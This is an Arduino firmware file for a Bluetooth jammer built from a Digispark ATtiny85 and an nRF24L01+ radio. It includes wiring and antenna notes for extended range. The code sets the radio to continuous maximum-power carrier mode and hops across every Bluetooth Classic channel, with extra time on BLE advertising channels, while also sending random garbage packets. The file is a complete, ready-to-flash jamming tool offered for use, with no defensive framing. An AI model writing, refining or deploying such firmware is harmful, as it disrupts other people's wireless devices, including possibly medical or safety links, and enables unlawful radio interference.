// ============================================================
//  Bluetooth Jammer — Version 2: Digispark ATtiny85 + nRF24L01+
//  Method : 2.4GHz channel hop + constant carrier / noise burst
//  Board  : Digispark (ATtiny85, 8MHz)
//  Module : nRF24L01+ (or nRF24L01+PA+LNA for extended range)
// ============================================================
//
//  HOW IT WORKS:
//    nRF24L01 operates in 2.4GHz band — same as Bluetooth.
//    Bluetooth Classic hops across 79 channels (2402–2480 MHz).
//    BLE uses 40 channels.
//
//    This firmware puts nRF24L01 into:
//      1. Constant Carrier Wave mode (direct RF noise)
//      2. Hops through all 79 Bluetooth channels at ~1ms per channel
//      3. Transmits max-power garbage packets on each channel
//      4. Uses PLL lock + CE pin to generate continuous RF energy
//
//    Result: broadband 2.4GHz noise that overwhelms BT receivers.
//
//  ANTENNA OPTIONS (see README for detailed wiring):
//    - nRF24L01+ built-in PCB antenna: ~0dBm, range ~10m
//    - nRF24L01+PA+LNA: +20dBm, external SMA antenna, range ~100m+
//    - Custom 2.4GHz dipole soldered to ANT pin
//
//  POWER:
//    nRF24L01+ : 1.9V–3.6V (use 3.3V from Digispark's regulator)
//    nRF24L01+PA+LNA: needs 3.3V at >150mA — add 100µF cap near VCC
//
//  LIBRARIES (install via Arduino IDE):
//    - RF24 by TMRh20 (search "RF24" in Library Manager)
//    - DigistumpArduino board package
//      URL: http://digistump.com/package_digistump_index.json
//
//  SPI on ATtiny85 (USI-based, software SPI):
//    The RF24 library supports software SPI on ATtiny85.
// ============================================================

#include <Arduino.h>
#include <SPI.h>
#include <RF24.h>

// ============================================================
//  PIN DEFINITIONS — Digispark ATtiny85
//
//  Digispark has 6 usable pins: P0–P5
//  P3 = USB D-, P4 = USB D+ (avoid if USB needed after flash)
//  P5 = /RESET (don't use)
//
//  nRF24L01+ pin mapping:
//    nRF24 Pin → Digispark Pin
//    ─────────────────────────
//    VCC       → 3V3  (use 3.3V pin, NOT 5V)
//    GND       → GND
//    CE        → P0   (chip enable)
//    CSN/CS    → P1   (chip select)
//    SCK       → P2   (SPI clock)
//    MOSI      → P4   (SPI data out) ← if USB not needed
//    MISO      → P3   (SPI data in)  ← if USB not needed
//
//  NOTE: After flashing via USB, P3 and P4 are free to use.
//  If you need to reflash later: disconnect nRF24 from P3/P4 first.
// ============================================================

#define CE_PIN    0    // P0
#define CSN_PIN   1    // P1

// nRF24L01 register addresses
#define NRF_CONFIG      0x00
#define NRF_EN_AA       0x01
#define NRF_EN_RXADDR   0x02
#define NRF_SETUP_AW    0x03
#define NRF_SETUP_RETR  0x04
#define NRF_RF_CH       0x05
#define NRF_RF_SETUP    0x06
#define NRF_STATUS      0x07
#define NRF_TX_ADDR     0x10
#define NRF_RX_PW_P0    0x11
#define NRF_DYNPD       0x1C
#define NRF_FEATURE     0x1D

// SPI commands
#define W_REGISTER      0x20
#define W_TX_PAYLOAD    0xA0
#define FLUSH_TX        0xE1
#define NOP             0xFF

// ── Bluetooth channel map ───────────────────────────────────
// BT Classic: 2402 MHz to 2480 MHz = RF channels 2–80 on nRF24
// BLE adv channels: 37=2402MHz(ch2), 38=2426MHz(ch26), 39=2480MHz(ch80)
// nRF24 channel N = 2400+N MHz

const uint8_t BT_CHANNELS[] = {
  // BLE advertising channels first (highest priority)
  2, 26, 80,
  // BT Classic channels (all 79)
  2,  3,  4,  5,  6,  7,  8,  9, 10, 11, 12, 13, 14, 15,
  16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29,
  30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43,
  44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57,
  58, 59, 60, 61, 62, 63, 64, 65, 66, 67, 68, 69, 70, 71,
  72, 73, 74, 75, 76, 77, 78, 79, 80
};

const int NUM_CHANNELS = sizeof(BT_CHANNELS);
int chIdx = 0;

// ── Noise payload (max 32 bytes for nRF24) ──────────────────
uint8_t noisePayload[32];

// ── Software SPI helpers (for ATtiny85 USI) ─────────────────
// RF24 library handles this internally when RF24 softspi is used.
// We use direct register writes for the carrier wave mode.

// Manual SPI byte transfer (bit-bang)
// Using P2=SCK, P4=MOSI, P3=MISO as defined by RF24 lib for ATtiny85.
// The RF24 library with SOFTSPI handles this — we just call it normally.

RF24 radio(CE_PIN, CSN_PIN);

// ── Write nRF24 register directly ───────────────────────────
void nrfWriteReg(uint8_t reg, uint8_t val) {
  digitalWrite(CSN_PIN, LOW);
  SPI.transfer(W_REGISTER | (reg & 0x1F));
  SPI.transfer(val);
  digitalWrite(CSN_PIN, HIGH);
}

// ── Enable Constant Carrier Wave mode ───────────────────────
// This puts the nRF24 transmitter into continuous TX mode,
// generating a pure carrier wave on the current channel.
// This is the most effective jamming mode.
void enableConstantCarrier() {
  // Must be in TX mode, CE high
  // Set CONT_WAVE bit (bit 7) and PLL_LOCK bit (bit 4) in RF_SETUP
  // RF_SETUP: CONT_WAVE=1, RF_DR_LOW=1(250kbps), PLL_LOCK=1, RF_PWR=11(max)
  nrfWriteReg(NRF_RF_SETUP, 0b10010111);
  // 0b10010111 = CONT_WAVE | RF_DR_LOW | PLL_LOCK | RF_PWR_MAX
  digitalWrite(CE_PIN, HIGH);  // CE high = transmit
}

// ── Disable constant carrier, go to standby ─────────────────
void disableConstantCarrier() {
  digitalWrite(CE_PIN, LOW);
  nrfWriteReg(NRF_RF_SETUP, 0b00000111); // back to normal max power
}

// ── Set channel and jam for N microseconds ──────────────────
void jamChannel(uint8_t channel, uint16_t durationUs) {
  disableConstantCarrier();
  nrfWriteReg(NRF_RF_CH, channel & 0x7F);
  delayMicroseconds(130);  // PLL settling time
  enableConstantCarrier();
  delayMicroseconds(durationUs);
}

// ── Fill noise payload with random bytes ────────────────────
void refreshPayload() {
  for (int i = 0; i < 32; i++) noisePayload[i] = random(0, 256);
}

// ── Setup ───────────────────────────────────────────────────
void setup() {
  // Digispark has no Serial by default (ATtiny85 has no UART)
  // Use LED on P1 for status (built-in LED on Digispark = P1)
  // Note: P1 is also CSN — LED will flicker during SPI, that's fine.

  pinMode(CE_PIN,  OUTPUT);
  pinMode(CSN_PIN, OUTPUT);
  digitalWrite(CE_PIN,  LOW);
  digitalWrite(CSN_PIN, HIGH);

  // SPI init
  SPI.begin();
  SPI.setDataMode(SPI_MODE0);
  SPI.setBitOrder(MSBFIRST);

  // Init nRF24
  radio.begin();
  radio.setPALevel(RF24_PA_MAX);       // maximum TX power
  radio.setDataRate(RF24_250KBPS);     // 250kbps = widest spectral spread
  radio.setAutoAck(false);             // no ACKs
  radio.setRetries(0, 0);             // no retries
  radio.setCRCLength(RF24_CRC_DISABLED); // no CRC
  radio.setPayloadSize(32);            // max payload
  radio.openWritingPipe((uint8_t*)"JJJJJ"); // dummy address
  radio.stopListening();               // TX mode

  // Disable auto-ack completely
  nrfWriteReg(NRF_EN_AA, 0x00);
  nrfWriteReg(NRF_SETUP_RETR, 0x00);
  nrfWriteReg(NRF_FEATURE, 0x00);

  refreshPayload();
}

// ── Main jam loop ───────────────────────────────────────────
void loop() {
  uint8_t ch = BT_CHANNELS[chIdx];

  // Mode 1: Constant carrier wave on this channel (1ms)
  jamChannel(ch, 1000);

  // Mode 2: Also send garbage packets while hopping
  disableConstantCarrier();
  nrfWriteReg(NRF_RF_CH, ch);
  refreshPayload();
  radio.writeFast(noisePayload, 32, true); // non-blocking write

  // Hop to next channel
  chIdx = (chIdx + 1) % NUM_CHANNELS;

  // Extra dwell on BLE advertising channels
  if (ch == 2 || ch == 26 || ch == 80) {
    jamChannel(ch, 2000); // 2x time on BLE adv channels
  }
}
